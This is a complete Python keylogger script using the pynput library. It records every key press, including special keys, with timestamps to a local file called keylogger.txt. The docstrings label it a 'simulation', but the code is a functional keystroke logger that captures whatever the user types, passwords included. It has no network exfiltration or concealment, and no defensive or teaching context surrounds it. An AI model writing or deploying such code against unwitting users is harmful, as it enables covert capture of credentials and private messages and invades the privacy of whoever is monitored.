from pynput.keyboard import Listener
import logging
import os
import time

def setup_logging():
    """Set up logging with proper file handling."""
    try:
        # Create keylogger.txt if it doesn't exist
        if not os.path.exists("keylogger.txt"):
            with open("keylogger.txt", "w") as f:
                f.write(f"Keylogger started at: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
        
        # Configure logging
        logging.basicConfig(
            filename="keylogger.txt",
            level=logging.DEBUG,
            format='%(asctime)s: %(message)s',
            datefmt='%Y-%m-%d %H:%M:%S'
        )
        return True
    except Exception as e:
        print(f"Error setting up logging: {e}")
        return False

def on_press(key):
    """Handle key press events."""
    try:
        # Log the character of the key
        if hasattr(key, 'char'):
            logging.info(f"{key.char}")
        else:
            # For special keys (e.g., space, enter, etc.)
            logging.info(f"{key}")
    except Exception as e:
        print(f"Error logging key press: {e}")

def main():
    """Main function to run the keylogger simulation."""
    if not setup_logging():
        return
    
    try:
        # Log startup
        logging.info("Keylogger simulation started")
        
        # Set up the listener
        with Listener(on_press=on_press) as listener:
            listener.join()
    except Exception as e:
        print(f"Error in keylogger: {e}")
        logging.error(f"Keylogger error: {e}")

if __name__ == "__main__":
    main()
